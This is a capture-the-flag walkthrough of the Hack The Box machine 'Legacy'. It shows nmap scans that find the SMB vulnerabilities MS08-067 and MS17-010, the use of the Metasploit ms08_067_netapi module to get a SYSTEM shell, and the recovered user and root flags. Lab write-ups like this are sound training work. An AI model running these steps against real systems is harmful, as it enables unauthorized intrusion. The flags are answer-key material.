>[!tldr] Legacy is a fairly straightforward #easy machine which demonstrates the potential security risks of SMB on #Windows. Only one publicly available exploit is required to obtain administrator access.

# Guided Mode

## Task 1. `How many TCP ports are open on Legacy?`
1. We will use `nmap` to scan all ports `-p-`
```shell
❯ nmap -sT 10.129.227.181 -p- -Pn
<SNIP>
PORT    STATE SERVICE
135/tcp open  msrpc
139/tcp open  netbios-ssn
445/tcp open  microsoft-ds
```
- **Task 1:** `3`

## Task 2. `What is the 2008 CVE ID for a vulnerability in SMB that allows for remote code execution?` 
1. I did a quick google search which had a couple of failed results
	- Note: The hint has the wrong syntax for `nmap`
		- `Give nmap the following option to scan SMB for vulnerabilities: --script=smb-vuln*.`
2. Next, I did another nmap scan including scripts to find vulnerabilities for smb
```shell
❯ nmap 10.129.227.181 -p135,139,445 -Pn -script "smb-vuln*"
<SNIP>
Host script results:
|_smb-vuln-ms10-061: ERROR: Script execution failed (use -d to debug)
|_smb-vuln-ms10-054: false
| smb-vuln-ms08-067:
|   VULNERABLE:
|   Microsoft Windows system vulnerable to remote code execution (MS08-067)
|     State: VULNERABLE
|     IDs:  CVE:CVE-2008-4250
|           The Server service in Microsoft Windows 2000 SP4, XP SP2 and SP3, Server 2003 SP1 and SP2,
|           Vista Gold and SP1, Server 2008, and 7 Pre-Beta allows remote attackers to execute arbitrary
|           code via a crafted RPC request that triggers the overflow during path canonicalization.
|
|     Disclosure date: 2008-10-23
|     References:
|       https://cve.mitre.org/cgi-bin/cvename.cgi?name=CVE-2008-4250
|_      https://technet.microsoft.com/en-us/library/security/ms08-067.aspx
| smb-vuln-ms17-010:
|   VULNERABLE:
|   Remote Code Execution vulnerability in Microsoft SMBv1 servers (ms17-010)
|     State: VULNERABLE
|     IDs:  CVE:CVE-2017-0143
|     Risk factor: HIGH
|       A critical remote code execution vulnerability exists in Microsoft SMBv1
|        servers (ms17-010).
|
|     Disclosure date: 2017-03-14
|     References:
|       https://technet.microsoft.com/en-us/library/security/ms17-010.aspx
|       https://blogs.technet.microsoft.com/msrc/2017/05/12/customer-guidance-for-wannacrypt-attacks/
|_      https://cve.mitre.org/cgi-bin/cvename.cgi?name=CVE-2017-0143
```
- The first vulnerability found is the answer
	- **Task 2:** `CVE-2008-4250`

## Task 3. `What is the name of the Metasploit module that exploits CVE-2008-4250?`
1. I will use `msfconsole` 
```shell
❯ msfconsole -q
msf > search CVE-2008-4250

Matching Modules
================

   #   Full Name                                                        Disclosure Date  Rank   Check  Name
   -   ---------                                                        ---------------  ----   -----  ----
   0   exploit/windows/smb/ms08_067_netapi                              2008-10-28       great  Yes    MS08-067 Microsoft Server Service Relative Path Stack Corruption
   1     \_ target: Automatic Targeting                                 .                .      .      .
   2     \_ target: Windows 2000 Universal                              .                .      .      .
   3     \_ target: Windows XP SP0/SP1 Universal                        .                .      .      .
   4     \_ target: Windows 2003 SP0 Universal                          .                .      .      .
<SNIP>
```
- **Task 3:** `ms08_067_netapi`

## Task 4. `When exploiting MS08-067, what user does execution run as? Include the information before and after the .`
1. After executing `exploit/windows/smb/ms08_067_netapi` target: `Automatic Targeting` I created a shell
2. *Making a shell was the wrong approach.* Inside `meterpreter`
```shell
meterpreter > getuid
Server username: NT AUTHORITY\SYSTEM
```
- **Task 4:** `NT AUTHORITY\SYSTEM`

## User Flag
1. I then made a shell and did some enumeration. Here are the important directories
```shell
Directory of C:\Documents and Settings

16/03/2017  08:07 ��    <DIR>          .
16/03/2017  08:07 ��    <DIR>          ..
16/03/2017  08:07 ��    <DIR>          Administrator
16/03/2017  07:29 ��    <DIR>          All Users
16/03/2017  07:33 ��    <DIR>          john
```
2. Then I went into `john` and found the `user.txt`
```shell
C:\Documents and Settings\john\Desktop>type user.txt
type user.txt
e69af0e4f443de7e36876fda4ec7644f
```
- **User Flag:** `e69af0e4f443de7e36876fda4ec7644f`

## Root Flag
1. I then went to `administrator` and read `root.txt`
```shell
C:\Documents and Settings\Administrator\Desktop>type root.txt
type root.txt
993442d258b0e0ec917cae9e695d5713
```
- **Root Flag:** `993442d258b0e0ec917cae9e695d5713`

## Task 7. `In addition to MS08-067, Legacy's SMB service is also vulnerable to another remote code execution vulnerability with a CVE ID from 2017. What is that ID?`
1. We can actually check the output from `task 2` to get the answer
```shell
for-wannacrypt-attacks/
|_      https://cve.mitre.org/cgi-bin/cvename.cgi?name=CVE-2017-0143
```
- **Task 7:** `CVE-2017-0143`

